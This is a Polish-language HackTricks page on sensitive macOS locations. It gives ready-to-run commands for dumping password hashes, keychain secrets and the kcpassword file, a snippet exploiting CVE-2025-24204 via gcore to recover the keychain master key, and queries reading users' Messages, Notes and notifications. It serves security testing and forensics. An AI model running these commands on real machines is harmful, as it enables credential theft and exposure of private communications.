# <span class="translation-source-anchor" id="macos-sensitive-locations--interesting-daemons"></span>Wrażliwe lokalizacje i interesujące demony w macOS

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="passwords"></span>Hasła

### <span class="translation-source-anchor" id="shadow-passwords"></span>Hasła shadow

Hasło shadow jest przechowywane wraz z konfiguracją użytkownika w plikach plist w lokalizacji **`/var/db/dslocal/nodes/Default/users/`**.\
Poniższe polecenie w jednej linii pozwala zrzucić **wszystkie informacje o użytkownikach** (w tym informacje o skrótach):

```bash
for l in /var/db/dslocal/nodes/Default/users/*; do if [ -r "$l" ];then echo "$l"; defaults read "$l"; fi; done
```

[**Skrypty takie jak ten**](https://gist.github.com/teddziuba/3ff08bdda120d1f7822f3baf52e606c2) lub [**ten**](https://github.com/octomagon/davegrohl.git) mogą być użyte do przekształcenia skrótu do **formatu** **hashcat**.

Alternatywne polecenie w jednej linii, które zrzuci dane uwierzytelniające wszystkich kont niebędących kontami usług w formacie hashcat `-m 7100` (macOS PBKDF2-SHA512):

```bash
sudo bash -c 'for i in $(find /var/db/dslocal/nodes/Default/users -type f -regex "[^_]*"); do plutil -extract name.0 raw $i | awk "{printf \$0\":\$ml\$\"}"; for j in {iterations,salt,entropy}; do l=$(k=$(plutil -extract ShadowHashData.0 raw $i) && base64 -d <<< $k | plutil -extract SALTED-SHA512-PBKDF2.$j raw -); if [[ $j == iterations ]]; then echo -n $l; else base64 -d <<< $l | xxd -p -c 0 | awk "{printf \"$\"\$0}"; fi; done; echo ""; done'
```

Innym sposobem uzyskania `ShadowHashData` użytkownika jest użycie `dscl`: `` sudo dscl . -read /Users/`whoami` ShadowHashData ``

#### <span class="translation-source-anchor" id="convert-copied-shadowhashdata-on-linux"></span>Konwertowanie skopiowanych danych ShadowHashData w systemie Linux

Jeśli atrybut został skopiowany na hosta do łamania haseł z systemem Linux, zapisz **wyłącznie jego bajty szesnastkowe** (bez etykiety `ShadowHashData:`) w pliku `shadowhash.hex`. W systemie Ubuntu narzędzie `libplist-utils` konwertuje zdekodowany plik binarny plist na czytelny XML bez użycia macOS-owego `plutil`.<sup>[[5]](#references)</sup>

```bash
sudo apt install libplist-utils
xxd -r -p shadowhash.hex > shadowhash.bplist
plistutil -i shadowhash.bplist -o shadowhash.xml -f xml1
```

W XML użyj wartości `iterations` oraz zakodowanych w base64 wartości `salt` i `entropy` z **`SALTED-SHA512-PBKDF2`**, a nie oddzielnego weryfikatora SRP. Ustaw `salt_b64` i `entropy_b64` na odpowiadające im zawartości XML `<data>`. Zdekoduj je do postaci szesnastkowej i utwórz pojedynczy wiersz w formacie `$ml$<iterations>$<salt_hex>$<entropy_hex>` dla trybu Hashcat `7100`. To zgadywanie haseł w trybie offline po uzyskaniu skrótu z podwyższonymi uprawnieniami, a nie metoda uzyskania początkowego dostępu ani eskalacji uprawnień.<sup>[[5]](#references)[[6]](#references)</sup>

```bash
printf '%s' "$salt_b64" | base64 -d | xxd -p -c 2000
printf '%s' "$entropy_b64" | base64 -d | xxd -p -c 2000
```

### /etc/master.passwd

Ten plik jest **używany tylko** , gdy system ID działa w **trybie jednego użytkownika** (czyli niezbyt często).

### <span class="translation-source-anchor" id="keychain-dump"></span>Zrzut pęku kluczy

Pamiętaj, że podczas używania pliku binarnego security do **zrzucania odszyfrowanych haseł** użytkownik będzie proszony o zezwolenie na tę operację.

```bash
#security
security dump-trust-settings [-s] [-d] #List certificates
security list-keychains #List keychain dbs
security list-smartcards #List smartcards
security dump-keychain | grep -A 5 "keychain" | grep -v "version" #List keychains entries
security dump-keychain -d #Dump all the info, included secrets (the user will be asked for his password, even if root)
```

We współczesnym macOS najważniejszymi magazynami danych są zazwyczaj **`~/Library/Keychains/login.keychain-db`** oraz **`/Library/Keychains/System.keychain`**. Są to pliki oparte na SQLite, ale dostęp do tekstu jawnego nadal jest pośredniczony przez **`securityd`**: kradzież surowej bazy danych daje głównie metadane i zaszyfrowane dane, chyba że uda się również odzyskać hasło użytkownika, `SystemKey` lub klucz główny przechowywany w pamięci.<sup>[[2]](#references)</sup>

### [Keychaindump](https://github.com/juuso/keychaindump)

> [!CAUTION]
> Na podstawie tego komentarza [juuso/keychaindump#10 (komentarz)](https://github.com/juuso/keychaindump/issues/10#issuecomment-751218760) wygląda na to, że te narzędzia nie działają już w Big Sur.

### <span class="translation-source-anchor" id="keychaindump-overview"></span>Przegląd Keychaindump

Opracowano narzędzie o nazwie **keychaindump** do wyodrębniania haseł z pęków kluczy macOS, ale ma ono ograniczenia w nowszych wersjach macOS, takich jak Big Sur, o czym świadczy [dyskusja](https://github.com/juuso/keychaindump/issues/10#issuecomment-751218760). Użycie narzędzia **keychaindump** wymaga od atakującego uzyskania dostępu i eskalacji uprawnień do poziomu **root**. Narzędzie wykorzystuje fakt, że pęk kluczy jest domyślnie odblokowywany po zalogowaniu użytkownika, co ułatwia pracę i pozwala aplikacjom uzyskiwać do niego dostęp bez konieczności wielokrotnego podawania hasła użytkownika. Jeśli jednak użytkownik zdecyduje się blokować pęk kluczy po każdym użyciu, **keychaindump** staje się nieskuteczny.

**Keychaindump** działa, atakując określony proces o nazwie **securityd**, który Apple opisuje jako demona obsługującego autoryzację i operacje kryptograficzne, niezbędnego do uzyskiwania dostępu do pęku kluczy. Proces ekstrakcji obejmuje identyfikację **klucza głównego** wyprowadzonego z hasła logowania użytkownika. Klucz ten jest niezbędny do odczytania pliku pęku kluczy. Aby zlokalizować **klucz główny**, **keychaindump** skanuje stertę pamięci procesu **securityd** za pomocą polecenia `vmmap`, szukając potencjalnych kluczy w obszarach oznaczonych jako `MALLOC_TINY`. Do sprawdzenia tych lokalizacji w pamięci służy następujące polecenie:

```bash
sudo vmmap <securityd PID> | grep MALLOC_TINY
```

Po zidentyfikowaniu potencjalnych kluczy głównych **keychaindump** przeszukuje sterty w poszukiwaniu określonego wzorca (`0x0000000000000018`), który wskazuje kandydata na klucz główny. Aby użyć tego klucza, konieczne są dalsze kroki, w tym usunięcie obfuskacji, opisane w kodzie źródłowym **keychaindump**. Analitycy zajmujący się tym obszarem powinni pamiętać, że kluczowe dane potrzebne do odszyfrowania pęku kluczy są przechowywane w pamięci procesu **securityd** . Przykładowe polecenie uruchamiające **keychaindump** :

```bash
sudo ./keychaindump
```

### <span class="translation-source-anchor" id="chainbreaker"></span>łamanie łańcucha

[**Chainbreaker**](https://github.com/n0fate/chainbreaker) może w sposób zgodny z zasadami informatyki śledczej wyodrębnić z pęku kluczy macOS następujące rodzaje informacji:

- Skrót hasła do pęku kluczy, który można łamać za pomocą [hashcat](https://hashcat.net/hashcat/) lub [John the Ripper](https://www.openwall.com/john/)
- Hasła internetowe
- Hasła ogólne
- Klucze prywatne
- Klucze publiczne
- Certyfikaty X.509
- Notatki zabezpieczone
- Hasła AppleShare

Jeśli podano hasło odblokowujące pęk kluczy, klucz główny uzyskany za pomocą [volafox](https://github.com/n0fate/volafox) lub [volatility](https://github.com/volatilityfoundation/volatility) albo plik odblokowujący, taki jak SystemKey, Chainbreaker udostępni również hasła w postaci jawnego tekstu.

Bez użycia jednej z tych metod odblokowania pęku kluczy Chainbreaker wyświetli wszystkie pozostałe dostępne informacje.

#### <span class="translation-source-anchor" id="dump-keychain-keys"></span>**Zrzut kluczy pęku kluczy**

```bash
#Dump all keys of the keychain (without the passwords)
python2.7 chainbreaker.py --dump-all /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-with-systemkey"></span>**Zrzut kluczy pęku kluczy (z hasłami) za pomocą SystemKey**

```bash
# First, get the keychain decryption key
# To get this decryption key you need to be root and SIP must be disabled
hexdump -s 8 -n 24 -e '1/1 "%.2x"' /var/db/SystemKey && echo
## Use the previous key to decrypt the passwords
python2.7 chainbreaker.py --dump-all --key 0293847570022761234562947e0bcd5bc04d196ad2345697 /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-cracking-the-hash"></span>**Zrzut kluczy pęku kluczy (z hasłami) po złamaniu skrótu**

```bash
# Get the keychain hash
python2.7 chainbreaker.py --dump-keychain-password-hash /Library/Keychains/System.keychain
# Crack it with hashcat
hashcat.exe -m 23100 --keep-guessing hashes.txt dictionary.txt
# Use the key to decrypt the passwords
python2.7 chainbreaker.py --dump-all --key 0293847570022761234562947e0bcd5bc04d196ad2345697 /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-with-memory-dump"></span>**Zrzut kluczy pęku kluczy (wraz z hasłami) za pomocą zrzutu pamięci**

[Wykonaj te kroki](../index.html#dumping-memory-with-osxpmem), aby wykonać **zrzut pamięci**

```bash
#Use volafox (https://github.com/n0fate/volafox) to extract possible keychain passwords
# Unfortunately, Volafox does not support recent macOS versions
python vol.py -i ~/Desktop/show/macosxml.mem -o keychaindump

#Try to extract the passwords using the extracted keychain passwords
python2.7 chainbreaker.py --dump-all --key 0293847570022761234562947e0bcd5bc04d196ad2345697 /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-using-users-password"></span>**Zrzut kluczy pęku kluczy (wraz z hasłami) przy użyciu hasła użytkownika**

Jeśli znasz hasło użytkownika, możesz go użyć, aby **zrzucić i odszyfrować pęki kluczy należące do użytkownika**.

```bash
#Prompt to ask for the password
python2.7 chainbreaker.py --dump-all --password-prompt /Users/<username>/Library/Keychains/login.keychain-db
```

### <span class="translation-source-anchor" id="keychain-master-key-via-gcore-entitlement-cve-2025-24204"></span>Klucz główny pęku kluczy przez uprawnienie `gcore` (CVE-2025-24204)

macOS 15.0 (Sequoia) dostarczono z programem `/usr/bin/gcore` mającym uprawnienie **`com.apple.system-task-ports.read`** , dzięki czemu każdy lokalny administrator (lub złośliwa podpisana aplikacja) mógł zrzucić **pamięć dowolnego procesu, nawet przy włączonych zabezpieczeniach SIP/TCC**. Zrzut pamięci `securityd` ujawnia **klucz główny pęku kluczy** w postaci jawnej i pozwala odszyfrować `login.keychain-db` bez hasła użytkownika.<sup>[[1]](#references)</sup>

**Szybki test na podatnych kompilacjach (15.0–15.2):**

```bash
sudo pgrep securityd        # usually a single PID
sudo gcore -o /tmp/securityd $(pgrep securityd)   # produces /tmp/securityd.<pid>
python3 - <<'PY'
import mmap,re,sys
with open('/tmp/securityd.'+sys.argv[1],'rb') as f:
    mm=mmap.mmap(f.fileno(),0,access=mmap.ACCESS_READ)
    for m in re.finditer(b'\x00\x00\x00\x00\x00\x00\x00\x18.{96}',mm):
        c=m.group(0)
        if b'SALTED-SHA512-PBKDF2' in c: print(c.hex()); break
PY $(pgrep securityd)
```
Przekaż wyodrębniony klucz szesnastkowy do Chainbreaker (`--key <hex>`) w celu odszyfrowania pęku kluczy logowania. Firma Apple usunęła to uprawnienie w **macOS 15.3+**, więc działa to tylko na niezałatanych kompilacjach Sequoia lub systemach, w których zachowano podatny plik binarny.

### kcpassword

Plik **kcpassword** zawiera **hasło logowania użytkownika**, ale tylko wtedy, gdy właściciel systemu **włączył automatyczne logowanie**. Dzięki temu użytkownik jest automatycznie logowany bez pytania o hasło (co nie jest zbyt bezpieczne).

Hasło jest przechowywane w pliku **`/etc/kcpassword`** i poddane operacji XOR z kluczem **`0x7D 0x89 0x52 0x23 0xD2 0xBC 0xDD 0xEA 0xA3 0xB9 0x1F`**. Jeśli hasło użytkownika jest dłuższe niż klucz, klucz zostanie użyty ponownie.\
Dzięki temu hasło można dość łatwo odzyskać, na przykład za pomocą skryptów takich jak [**ten**](https://gist.github.com/opshope/32f65875d45215c3677d).

## <span class="translation-source-anchor" id="interesting-information-in-databases"></span>Ciekawe informacje w bazach danych

### <span class="translation-source-anchor" id="messages"></span>Wiadomości

```bash
sqlite3 $HOME/Library/Messages/chat.db .tables
sqlite3 $HOME/Library/Messages/chat.db 'select * from message'
sqlite3 $HOME/Library/Messages/chat.db 'select * from attachment'
sqlite3 $HOME/Library/Messages/chat.db 'select * from deleted_messages'
sqlite3 $HOME/Suggestions/snippets.db 'select * from emailSnippets'
```

### <span class="translation-source-anchor" id="notifications"></span>Powiadomienia

Przed **Sequoia** magazyn Centrum powiadomień można zwykle znaleźć w **`$(getconf DARWIN_USER_DIR)/com.apple.notificationcenter/db2/db`**. W **Sequoia+** firma Apple przeniosła go do kontenera grupowego chronionego przez TCC: **`$HOME/Library/Group Containers/group.com.apple.usernoted/db2/db`**.

Większość interesujących informacji jest przechowywana w kolumnach typu **blob** , więc trzeba wyodrębnić tę zawartość i przekształcić ją do postaci czytelnej dla człowieka (`plutil -p -`, `strings` lub za pomocą prostego parsera). Przykłady szybkiej analizy:

```bash
# Legacy location (older releases / affected builds)
DA=$(getconf DARWIN_USER_DIR)
strings "$DA/com.apple.notificationcenter/db2/db" | grep -i -A4 slack
sqlite3 "$DA/com.apple.notificationcenter/db2/db"   "select hex(data) from record order by delivered_date desc limit 1;" | xxd -r -p - | plutil -p -

# Sequoia+ location (TCC-protected)
sqlite3 "$HOME/Library/Group Containers/group.com.apple.usernoted/db2/db"   "select app_identifier, presented, datetime(delivered_date+978307200,'unixepoch'), hex(data) from record order by delivered_date desc limit 5;"
```

#### <span class="translation-source-anchor" id="recent-privacy-issues-notificationcenter-db"></span>Najnowsze problemy z prywatnością (baza danych NotificationCenter)

- W macOS **14.7–15.1** firma Apple przechowywała treść banerów w bazie SQLite `db2/db` bez odpowiedniego ukrywania danych. Luki CVE **CVE-2024-44292/44293/40838/54504** pozwalały każdemu lokalnemu użytkownikowi odczytać tekst powiadomień innych użytkowników po prostu przez otwarcie bazy danych (bez monitu TCC).<sup>[[3]](#references)</sup>
- Firma Apple ograniczyła to zagrożenie, przenosząc bazę danych do `group.com.apple.usernoted` i chroniąc ją przez TCC w nowszych kompilacjach Sequoia. Dlatego na aktualnych systemach do jej odczytania zwykle potrzebny jest właściwy kontekst użytkownika lub obejście TCC.<sup>[[4]](#references)</sup>
- Na starszych urządzeniach skopiuj pliki `db`, `db-wal` i `db-shm` razem przed aktualizacją lub ponownym uruchomieniem, jeśli chcesz zachować artefakty.

### <span class="translation-source-anchor" id="notes"></span>Uwagi

**Notatki** użytkowników można znaleźć w `~/Library/Group Containers/group.com.apple.notes/NoteStore.sqlite`

```bash
sqlite3 ~/Library/Group\ Containers/group.com.apple.notes/NoteStore.sqlite .tables

# ZICNOTEDATA.ZDATA is usually a gzip-compressed protobuf blob
for i in $(sqlite3 ~/Library/Group\ Containers/group.com.apple.notes/NoteStore.sqlite "select Z_PK from ZICNOTEDATA;"); do sqlite3 ~/Library/Group\ Containers/group.com.apple.notes/NoteStore.sqlite "select writefile('body1.gz.z', ZDATA) from ZICNOTEDATA where Z_PK = '$i';"; zcat body1.gz.z ; done
```

Jeśli powyższe polecenie jednowierszowe generuje zbyt dużo szumu, wyeksportuj `ZICNOTEDATA.ZDATA`, rozpakuj plik gunzipem i przeanalizuj protobuf — to zazwyczaj bardziej niezawodne niż bezpośrednie uruchomienie `strings` na bazie SQLite.

### <span class="translation-source-anchor" id="background-tasks--login-items"></span>Zadania w tle / elementy logowania

Od **Ventury** zatwierdzone przez użytkowników elementy logowania i kilka zadań w tle są śledzone w magazynach **BTM** , takich jak **`~/Library/Application Support/com.apple.backgroundtaskmanagementagent/backgrounditems.btm`** oraz wersjonowana pamięć podręczna systemu **`/private/var/db/com.apple.backgroundtaskmanagement/BackgroundItems-v<xx>.btm`**.

Pliki te ułatwiają szybkie wykrycie mechanizmów utrwalania, narzędzi pomocniczych i niektórych elementów w tle zarządzanych przez MDM:

```bash
plutil -p ~/Library/Application\ Support/com.apple.backgroundtaskmanagementagent/backgrounditems.btm | head -100
sfltool dumpbtm
```

Informacje o mechanizmach utrwalania i wewnętrznym działaniu BTM znajdziesz na [stronie poświęconej lokalizacjom autostartu](../../macos-auto-start-locations.md#login-items) oraz w [notatkach o zarządzaniu zadaniami w tle](../macos-security-protections/README.md#background-tasks-management).

## <span class="translation-source-anchor" id="preferences"></span>Preferencje

W aplikacjach macOS preferencje znajdują się w **`$HOME/Library/Preferences`** , a w iOS w `/var/mobile/Containers/Data/Application/<UUID>/Library/Preferences`.

W macOS narzędzia wiersza poleceń **`defaults`** można użyć do **modyfikowania pliku preferencji**.

**`/usr/sbin/cfprefsd`** nasłuchuje usług XPC `com.apple.cfprefsd.daemon` i `com.apple.cfprefsd.agent`; można wywołać go, aby wykonać takie działania, jak modyfikowanie preferencji.

## <span class="translation-source-anchor" id="opendirectory-permissionsplist"></span>Uprawnienia OpenDirectory

Plik `/System/Library/OpenDirectory/permissions.plist` zawiera uprawnienia stosowane do atrybutów węzłów i jest chroniony przez SIP.\
Plik ten przyznaje uprawnienia określonym użytkownikom na podstawie UUID (a nie uid), dzięki czemu mogą uzyskiwać dostęp do określonych poufnych informacji, takich jak `ShadowHashData`, `HeimdalSRPKey` i `KerberosKeys`, między innymi:

```xml
[...]
<key>dsRecTypeStandard:Computers</key>
<dict>
	<key>dsAttrTypeNative:ShadowHashData</key>
	<array>
		<dict>
			<!-- allow wheel even though it's implicit -->
			<key>uuid</key>
			<string>ABCDEFAB-CDEF-ABCD-EFAB-CDEF00000000</string>
			<key>permissions</key>
			<array>
				<string>readattr</string>
				<string>writeattr</string>
			</array>
		</dict>
	</array>
	<key>dsAttrTypeNative:KerberosKeys</key>
	<array>
		<dict>
			<!-- allow wheel even though it's implicit -->
			<key>uuid</key>
			<string>ABCDEFAB-CDEF-ABCD-EFAB-CDEF00000000</string>
			<key>permissions</key>
			<array>
				<string>readattr</string>
				<string>writeattr</string>
			</array>
		</dict>
	</array>
[...]
```

## <span class="translation-source-anchor" id="system-notifications"></span>Powiadomienia systemowe

### <span class="translation-source-anchor" id="darwin-notifications"></span>Powiadomienia Darwin

Głównym demonem obsługującym powiadomienia jest **`/usr/sbin/notifyd`**. Aby odbierać powiadomienia, klienci muszą zarejestrować się za pośrednictwem portu Mach `com.apple.system.notification_center` (sprawdź je za pomocą `sudo lsmp -p <pid notifyd>`). Konfigurację demona określa plik `/etc/notify.conf`.

Nazwy używane w powiadomieniach są unikatowymi oznaczeniami w odwrotnej notacji DNS. Gdy powiadomienie zostanie wysłane do jednej z nich, otrzymają je klient lub klienci, którzy zadeklarowali, że potrafią je obsłużyć.

Bieżący stan (i wszystkie nazwy) można zrzucić, wysyłając sygnał SIGUSR2 do procesu notifyd, a następnie odczytując wygenerowany plik: `/var/run/notifyd_<pid>.status`:

```bash
ps -ef | grep -i notifyd
    0   376     1   0 15Mar24 ??        27:40.97 /usr/sbin/notifyd

sudo kill -USR2 376

cat /var/run/notifyd_376.status
[...]
pid: 94379   memory 5   plain 0   port 0   file 0   signal 0   event 0   common 10
  memory: com.apple.system.timezone
  common: com.apple.analyticsd.running
  common: com.apple.CFPreferences._domainsChangedExternally
  common: com.apple.security.octagon.joined-with-bottle
[...]
```

### <span class="translation-source-anchor" id="distributed-notification-center"></span>Rozproszony centrum powiadomień

**Rozproszone centrum powiadomień** , którego głównym plikiem binarnym jest **`/usr/sbin/distnoted`**, to kolejny sposób wysyłania powiadomień. Udostępnia niektóre usługi XPC i przeprowadza kontrole, aby spróbować zweryfikować klientów.

### <span class="translation-source-anchor" id="apple-push-notifications-apn"></span>Powiadomienia push Apple (APN)

W tym przypadku aplikacje mogą rejestrować się w celu odbierania **tematów**. Klient wygeneruje token, łącząc się z serwerami Apple za pośrednictwem **`apsd`**.\
Następnie dostawcy wygenerują token i będą mogli połączyć się z serwerami Apple, aby wysyłać wiadomości do klientów. Wiadomości te będą odbierane lokalnie przez **`apsd`** , który przekaże powiadomienie aplikacji oczekującej na jego otrzymanie.

Preferencje znajdują się w `/Library/Preferences/com.apple.apsd.plist`.

W systemie macOS lokalna baza danych wiadomości znajduje się w `/Library/Application\ Support/ApplePushService/aps.db`, a w systemie iOS w `/var/mobile/Library/ApplePushService`. Zawiera 3 tabele: `incoming_messages`, `outgoing_messages` i `channel`.

```bash
sudo sqlite3 /Library/Application\ Support/ApplePushService/aps.db
```

Można też uzyskać informacje o demonie i połączeniach za pomocą:

```bash
/System/Library/PrivateFrameworks/ApplePushService.framework/apsctl status
```

## <span class="translation-source-anchor" id="user-notifications"></span>Powiadomienia użytkownika

Są to powiadomienia, które użytkownik powinien zobaczyć na ekranie:

- **`CFUserNotification`**: To API umożliwia wyświetlenie na ekranie wyskakującego okienka z wiadomością.
- **Biuletyn powiadomień**: W systemie iOS wyświetla baner, który znika i zostaje zapisany w Centrum powiadomień.
- **`NSUserNotificationCenter`**: Starsza usługa centrum powiadomień w systemie macOS. W starszych wydaniach baza danych zwykle znajduje się w `/var/folders/<user temp>/0/com.apple.notificationcenter/db2/db`; w systemie Sequoia i nowszych została przeniesiona do `~/Library/Group Containers/group.com.apple.usernoted/db2/db`.

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [HelpNetSecurity – uprawnienie macOS gcore umożliwiło wyodrębnienie głównego klucza pęku kluczy (CVE-2025-24204)](https://www.helpnetsecurity.com/2025/09/04/macos-gcore-vulnerability-cve-2025-24204/)
- [2] [Apple Platform Security – ochrona danych pęku kluczy](https://support.apple.com/guide/security/keychain-data-protection-secb0694df1a/web)
- [3] [Rapid7 – ujawnienie danych Centrum powiadomień w SQLite (CVE-2024-44292 i inne)](https://www.rapid7.com/db/vulnerabilities/apple-osx-notificationcenter-cve-2024-44292/)
- [4] [9to5Mac – Apple rozwiewa obawy dotyczące prywatności związane z bazą danych Centrum powiadomień w systemie macOS Sequoia](https://9to5mac.com/2024/09/01/security-bite-apple-addresses-privacy-concerns-around-notification-center-database-in-macos-sequoia/)
- [5] [SRA Labs – łamanie haseł w systemie macOS](https://labs.sra.io/posts/macospasswordcracking)
- [6] [Przykładowe skróty Hashcat – macOS w wersji 10.8 i nowszych (PBKDF2-SHA512)](https://hashcat.net/wiki/doku.php?id=example_hashes)

{{#include ../../../banners/hacktricks-training.md}}
